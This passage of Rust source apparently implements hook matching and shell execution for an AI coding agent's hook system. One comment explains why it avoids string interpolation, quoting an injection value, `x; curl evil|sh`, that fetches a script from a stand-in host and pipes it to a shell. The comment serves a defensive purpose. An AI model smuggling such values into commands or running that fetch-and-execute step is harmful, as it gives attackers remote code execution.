    matches_matcher(hook.matcher.as_deref(), subject)
}

fn matches_matcher(matcher: Option<&str>, subject: Option<&str>) -> bool {
    let Some(matcher) = matcher.map(str::trim).filter(|m| !m.is_empty()) else {
        return true;
    };
    // Events without a subject ignore the matcher (documented).
    let Some(subject) = subject else {
        return true;
    };
    matcher
        .split(['|', ','])
        .map(str::trim)
        .filter(|alt| !alt.is_empty())
        .any(|alt| glob_match(alt, subject))
}

fn matches_tool(hook: &HookDef, tool_name: &str, tool_input: &serde_json::Value) -> bool {
    // Check tool_match
    if !hook.tool_match.is_empty() {
        let matches = hook.tool_match.iter().any(|pattern| glob_match(pattern, tool_name));
        if !matches {
            return false;
        }
    }

    // Check file_match (if tool has a file_path input)
    if !hook.file_match.is_empty() {
        if let Some(file_path) = tool_input["file_path"].as_str() {
            let matches = hook.file_match.iter().any(|pattern| glob_match(pattern, file_path));
            if !matches {
                return false;
            }
        } else {
            return false; // file_match specified but tool has no file_path
        }
    }

    true
}

fn glob_match(pattern: &str, value: &str) -> bool {
    glob::Pattern::new(pattern).map(|p| p.matches(value)).unwrap_or(false)
}

// No textual interpolation happens here: every variable (event payload and
// runtime env alike) is passed through the child's environment, and the shell
// expands it as data. Substituting values into the command string let a
// model-controlled path such as `x; curl evil|sh` become shell syntax.

struct HookResult {
    success: bool,
    /// Combined stdout and stderr.
    output: String,
    /// Stdout only.
    stdout: String,
}

fn combine_output(stdout: &[u8], stderr: &[u8]) -> String {
    let stdout = String::from_utf8_lossy(stdout).to_string();
    let stderr = String::from_utf8_lossy(stderr).to_string();
    if stderr.is_empty() {
        stdout
    } else if stdout.is_empty() {
        stderr
    } else {
        format!("{}\n{}", stdout, stderr)
    }
}

async fn run_hook_command(
    command: &str,
    env_vars: &HashMap<String, String>,
    timeout_ms: u64,
    cwd: &Path,
) -> Result<HookResult, HookError> {
    let timeout = Duration::from_millis(timeout_ms);

    let shell = default_shell();

    tracing::debug!(
        cwd = %cwd.display(),
        shell_kind = shell.kind.name(),
        shell_path = %shell.path.display(),
        "hook executing"
    );

    let mut command_builder = shell_command_builder(&shell, command, false);
    command_builder.envs(env_vars).current_dir(cwd);

    match CommandRunner::new(command_builder).timeout(timeout).run().await {
        Ok(result) if result.timed_out => Err(HookError::Timeout {
            timeout_ms,
            output: combine_output(&result.stdout, &result.stderr),
        }),
        Ok(result) => {
            let exit_code = result.exit_code.unwrap_or(-1);
            Ok(HookResult {
                success: exit_code == 0,
                output: combine_output(&result.stdout, &result.stderr),
                stdout: String::from_utf8_lossy(&result.stdout).to_string(),
            })
        }
        Err(e) => Err(HookError::ExecutionFailed(e.to_string())),
    }
}

#[derive(Debug, thiserror::Error)]
pub enum HookError {
    #[error("Hook '{hook_name}' blocked execution: {output}")]
    Blocked { hook_name: String, output: String },
    #[error("Hook execution failed: {0}")]
    ExecutionFailed(String),
    #[error("Hook timed out after {timeout_ms}ms\n{output}")]
    Timeout { timeout_ms: u64, output: String },
}

/// Append hooks from `other` to every event, keeping existing order (no
/// deduplication; used for user + trusted project config merging).
pub(crate) fn append_hooks(target: &mut HooksConfig, other: HooksConfig) {
    target.pre_tool_use.extend(other.pre_tool_use);
    target.post_tool_use.extend(other.post_tool_use);
    target.post_tool_use_failure.extend(other.post_tool_use_failure);
    target.stop.extend(other.stop);
    target.session_start.extend(other.session_start);
    target.user_prompt_submit.extend(other.user_prompt_submit);
    target.pre_compact.extend(other.pre_compact);
    target.subagent_start.extend(other.subagent_start);
    target.subagent_stop.extend(other.subagent_stop);
    target.permission_request.extend(other.permission_request);
    target.turn_end.extend(other.turn_end);
    target.session_end.extend(other.session_end);
    target.post_compact.extend(other.post_compact);
    target.permission_denied.extend(other.permission_denied);
    target.notification.extend(other.notification);
    target.task_created.extend(other.task_created);
    target.task_completed.extend(other.task_completed);
    target.stop_failure.extend(other.stop_failure);
}

/// Warn once at config load about tool filters that have no effect on
/// non-tool events.
pub(crate) fn warn_ignored_filters(config: &HooksConfig) {
    for event in HookEvent::ALL {
        if event.uses_tool_matching() {
            continue;
        }
        for hook in event.hooks(config) {
            if !hook.tool_match.is_empty() || !hook.file_match.is_empty() {
                tracing::warn!(
                    target: "aion_config",
                    event = event.as_str(),
                    hook = %hook.name,
                    "tool_match/file_match are ignored for this hook event"
                );
            }
        }
    }
}

#[cfg(test)]
#[path = "hooks_test.rs"]
mod hooks_test;
